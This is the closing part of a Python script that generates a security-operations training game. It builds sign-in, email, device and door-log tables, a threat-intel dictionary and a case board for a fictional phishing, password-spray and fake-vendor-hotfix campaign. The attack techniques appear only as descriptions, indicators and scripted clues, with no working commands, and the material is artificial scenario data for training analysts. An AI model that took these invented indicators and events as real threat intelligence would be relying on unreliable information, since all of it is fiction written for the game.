                {"unless": "dev_locked_out", "label": "How was last night?",
                 "text": "Quiet for us. The internet blip at three, then nothing. The 4 am trucks were even on time."},
                COFFEE_TOPIC,
            ],
        }},
    }


TABLE_INFO = {
    "SigninLogs": {"description": "One row per sign-in attempt to company apps.",
                   "columns": ["TimeGenerated", "UserPrincipalName", "AppDisplayName", "IPAddress", "City",
                               "Country", "DeviceName", "DeviceId", "ResultType", "ResultDescription", "MfaDetail"],
                   "summary_columns": ["TimeGenerated", "UserPrincipalName", "IPAddress", "City", "DeviceName", "MfaDetail"]},
    "Devices": {"description": "Company-managed devices and their compliance state.",
                "columns": ["DeviceId", "DeviceName", "Owner", "OS", "Compliant", "EnrolledOn"],
                "summary_columns": ["DeviceName", "Owner", "Compliant", "OS"]},
    "TravelRequests": {"description": "Business travel requests from the HR system.",
                       "columns": ["RequestId", "Employee", "Destination", "DepartDate", "ReturnDate", "Status", "ApprovedBy"],
                       "summary_columns": ["RequestId", "Employee", "Destination", "DepartDate", "ReturnDate", "Status"]},
    "ChangeRequests": {"description": "IT's change calendar: planned changes, their owners and time windows.",
                       "columns": ["ChangeId", "Title", "Owner", "WindowStart", "WindowEnd", "Status", "Details"],
                       "summary_columns": ["ChangeId", "Title", "Owner", "WindowStart", "Status"]},
    "EmailEvents": {"description": "One row per email delivered to or sent from company mailboxes.",
                    "columns": ["TimeGenerated", "SenderAddress", "RecipientAddress", "Subject", "DeliveryAction", "UrlCount",
                                "AttachmentName"],
                    "summary_columns": ["TimeGenerated", "SenderAddress", "RecipientAddress", "Subject"]},
    "UrlClickEvents": {"description": "Clicks on links in email, with the safe-links verdict.",
                       "columns": ["TimeGenerated", "AccountUpn", "Url", "ActionType"],
                       "summary_columns": ["TimeGenerated", "AccountUpn", "Url", "ActionType"]},
    "DeviceEvents": {"description": "Endpoint events from company devices: programs started, files created or renamed, "
                                    "scheduled tasks, services, local accounts, remote logons, network connections. "
                                    "Collected from Fri 11 Dec, 12:00.",
                     "columns": ["TimeGenerated", "DeviceName", "ActionType", "AccountName", "FileName", "FolderPath",
                                 "CommandLine", "InitiatingProcess", "RemoteIP", "Details"],
                     "summary_columns": ["TimeGenerated", "DeviceName", "ActionType", "FileName", "InitiatingProcess"],
                     "since_night": 3},
    "DoorAccessLogs": {"description": "Door events from the badge and keypad system: which door, how, by whom, and "
                                      "whether it opened. Connected to Nightjar on Sunday.",
                       "columns": ["TimeGenerated", "Door", "Method", "Credential", "Result"],
                       "summary_columns": ["TimeGenerated", "Door", "Method", "Credential", "Result"],
                       "since_night": 5},
    "MailboxAuditLogs": {"description": "Mailbox activity: rules, permissions, auto-replies, searches and items opened.",
                         "columns": ["TimeGenerated", "UserId", "Operation", "ClientIP", "Details"],
                         "summary_columns": ["TimeGenerated", "UserId", "Operation", "ClientIP", "Details"]},
}


# Threat intel: what outside feeds and IT's own notes say about indicators seen this week.
# Available from night 3, when the licence comes through. Keys are lower case.
INTEL_FROM_NIGHT = 3
INTEL = {
    **{ip: {"_since": 4, "type": "IP address", "verdict": "Malicious", "first_seen": "2026-12-09", "feeds": 2,
            "tags": ["password spraying", "hosting provider"],
            "summary": "A hosting provider's server in Amsterdam. Two feeds list it this week for password spraying "
                       "against Microsoft 365 companies over IMAP and SMTP."} for ip in SPRAY_IPS},
    DROP_DOMAIN: {"_since": 4, "type": "Domain", "verdict": "Malicious", "first_seen": "2026-12-01", "feeds": 3,
                  "tags": ["data theft", "throwaway mailboxes"],
                  "summary": "Free throwaway mailboxes used as drop boxes for stolen mail. Three feeds list it."},
    KESTREL_IP: {"_since": 4, "type": "IP address", "verdict": "Benign", "first_seen": "2021-03-14", "feeds": 0,
                 "tags": ["vendor", "Kestrel Systems"],
                 "summary": "Kestrel Systems Ltd's office in Leeds: the Warehouse Portal vendor, allowed through the "
                            "vendor access gateway (Halden & Rowe's note)."},
    "kestrelupgrade.exe": {"_since": 4, "type": "File", "verdict": "Benign", "first_seen": "2024-06-02", "feeds": 0,
                           "tags": ["vendor tool", "signed"],
                           "summary": "Kestrel Systems' signed upgrade tool for the Warehouse Portal."},
    HOTFIX_DOMAIN: {"_since": 5, "type": "Domain", "verdict": "Malicious", "first_seen": "2026-12-11", "feeds": 1,
                    "tags": ["newly registered", "look-alike", "vendor impersonation"],
                    "summary": "Registered on Friday, with the same registrant email as northgate-freight-invoices.example "
                               "and dublin-logistics-summit.example. Kestrel Systems' real domain is kestrelsystems.example."},
    HOTFIX_FILE.lower(): {"_since": 5, "type": "File", "verdict": "Malicious", "first_seen": "2026-12-13", "feeds": 2,
                          "tags": ["remote access tool", "unsigned"],
                          "summary": "Not a Kestrel file. A remote access tool dressed up as a vendor patch: it reads "
                                     "Windows' sign-in secrets and takes orders from 198.51.100.77."},
    EXFIL_IP: {"_since": 5, "type": "IP address", "verdict": "Malicious", "first_seen": "2026-12-01", "feeds": 3,
               "tags": ["data theft", "file upload"],
               "summary": f"The upload server behind files.{DROP_DOMAIN}, the throwaway drop service."},
    C2_IP: {"type": "IP address", "verdict": "Malicious", "first_seen": "2026-11-28", "feeds": 3,
            "tags": ["malware download", "PowerShell stager"],
            "summary": "Serves PowerShell download scripts used in macro-document campaigns. Three feeds list it as a "
                       "command-and-control address."},
    "dublin-logistics-summit.example": {
        "type": "Domain", "verdict": "Suspicious", "first_seen": "2026-12-08", "feeds": 1,
        "tags": ["newly registered", "look-alike"],
        "summary": "Registered four days ago. No website, only a mail server. One feed flags it for sending documents "
                   "with macros."},
    "northgate-freight-invoices.example": {
        "type": "Domain", "verdict": "Malicious", "first_seen": "2026-12-03", "feeds": 4,
        "tags": ["phishing", "adversary-in-the-middle"],
        "summary": "Hosts a fake sign-in page that relays logins to the real service and steals the session. A "
                   "look-alike of Northgate Freight's real domain, northgatefreight.example."},
    "northgatefreight.example": {
        "type": "Domain", "verdict": "Benign", "first_seen": "2009-04-17", "feeds": 0, "tags": ["supplier"],
        "summary": "Northgate Freight's real domain, registered in 2009. A long-standing Halden & Rowe supplier."},
    ATTACKER_IP: {"type": "IP address", "verdict": "Malicious", "first_seen": "2026-12-02", "feeds": 3,
                  "tags": ["rented server, Frankfurt", "phishing proxy"],
                  "summary": "A rented server in a Frankfurt data centre, linked this month to phishing proxies that "
                             "steal sign-in sessions."},
    NEW_OFFICE_IP: {"type": "IP address", "verdict": "Benign", "first_seen": "2026-12-10", "feeds": 0,
                    "tags": ["Halden & Rowe", "office line"],
                    "summary": "Halden & Rowe's new office internet line, live since 10 December. Some location "
                               "databases still place it in Reykjavik, Iceland."},
    OFFICE_IP: {"type": "IP address", "verdict": "Benign", "first_seen": "2019-06-03", "feeds": 0,
                "tags": ["Halden & Rowe", "office line"],
                "summary": "Halden & Rowe's old office internet line, due to be switched off."},
    LISBON_IP: {"type": "IP address", "verdict": "Unknown", "first_seen": "2024-02-11", "feeds": 0,
                "tags": ["hotel Wi-Fi", "shared"],
                "summary": "Guest Wi-Fi at a hotel in Lisbon. Shared by many guests; no reports of abuse."},
    TOM_PHONE_IP: {"type": "IP address", "verdict": "Unknown", "first_seen": "2023-08-30", "feeds": 0,
                   "tags": ["commercial VPN", "shared"],
                   "summary": "An exit node of a commercial VPN in Amsterdam. Shared by many users; no reports of abuse."},
    ARCHIVE_EXE.lower(): {"type": "File", "verdict": "Benign", "first_seen": "2023-05-22", "feeds": 0,
                          "tags": ["IT tool", "known good"],
                          "summary": "The Halden Archive agent, installed by IT on FS-01 in 2023. Known good on this network."},
    "powershell.exe": {"type": "File", "verdict": "Benign", "first_seen": "2009-10-22", "feeds": 0,
                       "tags": ["built into Windows"],
                       "summary": "Built into Windows. Not suspicious on its own: what matters is what it's asked to "
                                  "do, and what started it."},
    LURE_FILE.lower(): {"type": "File", "verdict": "Malicious", "first_seen": "2026-12-09", "feeds": 2,
                        "tags": ["macro document", "phishing attachment"],
                        "summary": "Seen in a macro-document campaign this month: the macro starts hidden PowerShell "
                                   "that downloads from 198.51.100.77."},
}


def build_night(night, prev_clock, tables, incidents, people, analyst="j.doe"):
    day = night["day"]
    clock = iso(day + timedelta(hours=2, minutes=31))
    end = iso(day + timedelta(hours=8, minutes=30))
    ch_rows, _ = change_rows(clock)
    night_tables = {}
    for name, info in TABLE_INFO.items():
        if info.get("since_night", 1) > night["number"]:
            continue  # Not connected to the SIEM yet.
        if name == "ChangeRequests":
            rows = ch_rows
        else:
            rows = [r for r in tables[name] if "TimeGenerated" not in r or r["TimeGenerated"] < end]
        night_tables[name] = {k: v for k, v in info.items() if k != "since_night"} | {"rows": rows}
    mail = []
    for m in all_mail():
        if m["time"] >= clock:
            continue
        m = dict(m)
        if prev_clock and m["time"] < prev_clock:
            m["read"] = True
        mail.append(m)
    queue = [q for q in QUEUE if q["created"] < clock and (not prev_clock or q["created"] >= prev_clock)]
    queue.sort(key=lambda q: q["created"], reverse=True)
    # Tags span the whole week, so evidence and decoys are trimmed to tonight's rows. Every
    # task must keep some evidence (the tests also check it was logged before its alert).
    known = {r["_id"] for t in night_tables.values() for r in t["rows"]} | {m["id"] for m in mail}
    for inc in incidents:
        for cp in inc["checkpoints"]:
            cp["row_ids"] = [i for i in cp["row_ids"] if i in known]
            assert cp["row_ids"], f"{inc['id']}/{cp['id']}: no evidence in {night['id']}"
        for d in inc["decoys"]:
            d["row_ids"] = [i for i in d["row_ids"] if i in known]
            assert d["row_ids"], f"{inc['id']}: decoy '{d['label']}' has no rows in {night['id']}"
    return {
        "format_version": FORMAT_VERSION,
        "id": night["id"],
        "night": night["number"],
        "date_label": night["date"],
        "start_focus": START_FOCUS[night["number"] - 1],
        "title": f"Night {night['number']}: {night['title']}",
        "company": "Halden & Rowe (placeholder name)",
        "analyst": analyst,
        "shift_clock": clock,
        "shift_end": end,
        "queue": queue,
        "mail": mail,
        "tables": night_tables,
        "incidents": incidents,
        **({"intel": {k: {kk: vv for kk, vv in v.items() if kk != "_since"} for k, v in INTEL.items()
                      if v.get("_since", INTEL_FROM_NIGHT) <= night["number"]}}
           if night["number"] >= INTEL_FROM_NIGHT else {}),
        **people,
    }


# The case board: what the week's clues are, and which task (or flag) earns each.
CLUES = [
    {"id": "c_northgate", "night": 2, "from": "ALR-10471/cp_email", "title": "A fake Northgate invoice",
     "text": "A look-alike supplier domain sent Aisha a fake invoice with one link."},
    {"id": "c_frankfurt", "night": 2, "from": "ALR-10471/cp_replay", "title": "A stolen session",
     "text": f"Aisha's session was replayed from a rented server ({ATTACKER_IP}). No password needed."},
    {"id": "c_bank", "night": 2, "from": "ALR-10471/cp_bec", "title": "New bank details",
     "text": "From Aisha's account: please change Northgate's bank details. They were after a payment."},
    {"id": "c_summit", "night": 3, "from": "ALR-10491/cp_lure", "title": "A conference agenda",
     "text": "A look-alike summit domain sent Jon a document with a macro."},
    {"id": "c_c2", "night": 3, "from": "ALR-10491/cp_c2", "title": C2_IP,
     "text": "The macro's PowerShell took its orders from this server."},
    {"id": "c_spray", "night": 4, "from": "ALR-10505/cp_spray", "title": "A password spray",
     "text": "Ten accounts tried at once over old mail apps. Clara's password worked."},
    {"id": "c_drop", "night": 4, "from": "ALR-10505/cp_rule", "title": DROP_DOMAIN,
     "text": "Clara's mail was forwarded to a throwaway drop box. Jon's price list went to the same place."},
    {"id": "c_doorcall", "night": 4, "from": "flag:door_code_reported", "title": "A call for the door code",
     "text": "Someone posing as Kestrel asked dispatch for the server room code. You had it changed."},
    {"id": "c_hotfix", "night": 5, "from": "ALR-10531/cp_lure", "title": "A fake Kestrel hotfix",
     "text": "A third look-alike domain, registered by the same people as the Northgate and summit domains."},
    {"id": "c_c2_again", "night": 5, "from": "ALR-10531/cp_c2", "title": f"{C2_IP}, again",
     "text": "The fake hotfix called the same server as Friday's macro."},
    {"id": "c_door", "night": 5, "from": "ALR-10529/cp_attempts", "title": "The server room door",
     "text": "Someone followed Dev in and went straight for the server room."},
]


def main():
    rng = random.Random(SEED)
    w = build_world(rng)
    story_lena(w)
    story_new_line(w)
    story_tom(w)
    story_aisha(w)
    story_owen(w)
    story_nadia(w)
    story_endpoints(w)
    story_archive(w)
    story_jon(w)
    story_kestrel(w)
    story_spray(w)
    story_jon_token(w)
    story_second_lure(w)
    story_door(w)
    story_hotfix(w)
    story_kiosk(w)
    tables, ids = w.finish()
    _, ch_ids = change_rows("")
    ids.update(ch_ids)

    nights = [
        build_night(NIGHTS[0], None, tables, [incident_lena(ids), incident_new_line(ids)], night1_people()),
        build_night(NIGHTS[1], "2026-12-10T02:31:00Z", tables,
                    [incident_tom(ids, tables), incident_aisha(ids), incident_owen(ids), incident_nadia(ids)],
                    night2_people()),
        build_night(NIGHTS[2], "2026-12-11T02:31:00Z", tables, [incident_archive(ids), incident_jon(ids)],
                    night3_people()),
        build_night(NIGHTS[3], "2026-12-12T02:31:00Z", tables,
                    [incident_kestrel(ids), incident_spray(ids, tables), incident_second_lure(ids),
                     incident_jon_token(ids)], night4_people()),
        build_night(NIGHTS[4], "2026-12-13T02:31:00Z", tables,
                    [incident_door_held(ids), incident_door_open(ids), incident_hotfix(ids), incident_kiosk(ids)],
                    night5_people()),
    ]
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    for shift in nights:
        path = OUT_DIR / f"{shift['id']}.json"
        path.write_text(json.dumps(shift, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
        print(f"Wrote {path.relative_to(ROOT)}", {n: len(t["rows"]) for n, t in shift["tables"].items()})

    campaign = {
        "format_version": 1,
        "title": "Night rota",
        "dates": "Thu 10 \u2013 Mon 14 December",
        "promotion": "Tier 2 analyst",
        "nights": [{"id": n["id"], "number": n["number"], "date": n["date"], "title": n["title"],
                    "teaser": n["teaser"], "shift": f"res://data/shifts/{n['id']}.json"} for n in NIGHTS]
                  + [{"id": f"night{num}", "number": num, "date": date, "title": "", "teaser": "", "shift": ""}
                     for num, date in LATER_NIGHTS],
        "clues": CLUES,
    }
    CAMPAIGN.write_text(json.dumps(campaign, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
    print(f"Wrote {CAMPAIGN.relative_to(ROOT)}")


if __name__ == "__main__":
    main()
